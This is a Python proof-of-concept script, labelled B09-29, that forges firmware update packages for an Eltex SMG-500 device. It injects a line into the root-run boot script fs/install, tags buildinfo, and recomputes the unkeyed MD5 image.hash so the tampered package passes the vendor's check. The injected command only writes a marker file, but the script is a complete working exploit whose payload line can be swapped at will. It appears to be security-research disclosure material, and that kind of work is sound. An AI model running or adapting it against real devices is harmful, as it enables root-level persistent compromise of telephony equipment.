#!/usr/bin/env python3
"""B09-29 PoC: forge Eltex SMG-500 update packages (firmware.tar.gz layout expected by /usr/local/scripts/test_firmware).

Two variants of the SAME tampered payload are written:
  fw_orighash.tar.gz  - keeps the vendor's image.hash  (control: must be rejected, "Bad Hash")
  fw_rehash.tar.gz    - image.hash recomputed by the attacker over the tampered members (no key needed)

Tampering: (1) fs/install inside smg500_fs gets one extra line that drops /tmp/disk/ATTACKER_MARKER at every boot
           (rc.params runs /tmp/fs/install as root); (2) buildinfo gets a trailing marker line.
usage: forge.py <firmware.bin> <outdir>
"""
import hashlib, io, sys, tarfile
from pathlib import Path

fw, out = Path(sys.argv[1]), Path(sys.argv[2])
out.mkdir(parents=True, exist_ok=True)
orig = {}
with tarfile.open(fw, "r:gz") as t:
    for m in t.getmembers():
        if m.isfile():
            orig[Path(m.name).name] = (m.mode, t.extractfile(m).read())

# glob ("cat *") order inside image/ under LC_ALL=C, after image.hash was moved away
ORDER = ["buildinfo", "smg500_devtree", "smg500_fs", "smg500_fs_upd", "smg500_initrd", "smg500_kernel", "version"]

src = tarfile.open(fileobj=io.BytesIO(orig["smg500_fs"][1]), mode="r:gz")
buf = io.BytesIO()
patched_install = None
with tarfile.open(fileobj=buf, mode="w:gz", compresslevel=6) as dst:
    for m in src.getmembers():
        data = src.extractfile(m).read() if m.isfile() else None
        if m.name == "./fs/install":
            assert m.isfile() and m.mode & 0o111, m.name
            first, rest = data.split(b"\n", 1)
            ins = (b"\n# >>> B09-29 PoC: added by the attacker; runs as root at every boot via /etc/init.d/rc.params\n"
                   b'echo "uid=$(id -u) origin=attacker-fs-install" > /tmp/disk/ATTACKER_MARKER\n'
                   b"# <<<\n")
            patched_install = first + b"\n" + ins + rest
            data = patched_install
            m.size = len(data)                      # the member grew; keep the header consistent
        dst.addfile(m, io.BytesIO(data) if data is not None else None)
new_fs = buf.getvalue()

members = dict(orig)
members["smg500_fs"] = (orig["smg500_fs"][0], new_fs)
members["buildinfo"] = (orig["buildinfo"][0], orig["buildinfo"][1] + b"PATCHED_BY=attacker-B09-29-PoC\n")

h = hashlib.md5()
for n in ORDER:
    h.update(members[n][1])
vendor_hash = orig["image.hash"][1]
forged_hash = (h.hexdigest() + "  -\n").encode()

for tag, hashline in (("fw_orighash", vendor_hash), ("fw_rehash", forged_hash)):
    p = out / f"{tag}.tar.gz"
    with tarfile.open(p, "w:gz") as dst:
        for n in ORDER + ["image.hash"]:
            mode, data = members[n]
            if n == "image.hash":
                data = hashline                      # vendor value (control) or the attacker's recomputed value
            ti = tarfile.TarInfo("image/" + n)
            ti.mode, ti.size, ti.mtime = mode, len(data), 1700000000
            dst.addfile(ti, io.BytesIO(data))
    print(f"{p.name:22s} {p.stat().st_size:9d} bytes  image.hash={hashline.decode().strip()!r}")

print("vendor image.hash      ", vendor_hash.decode().strip())
print("attacker image.hash    ", forged_hash.decode().strip())
(out / "patched_install.sh").write_bytes(patched_install)
print("patched fs/install: first 6 lines")
print("\n".join(patched_install.decode().split("\n")[:6]))
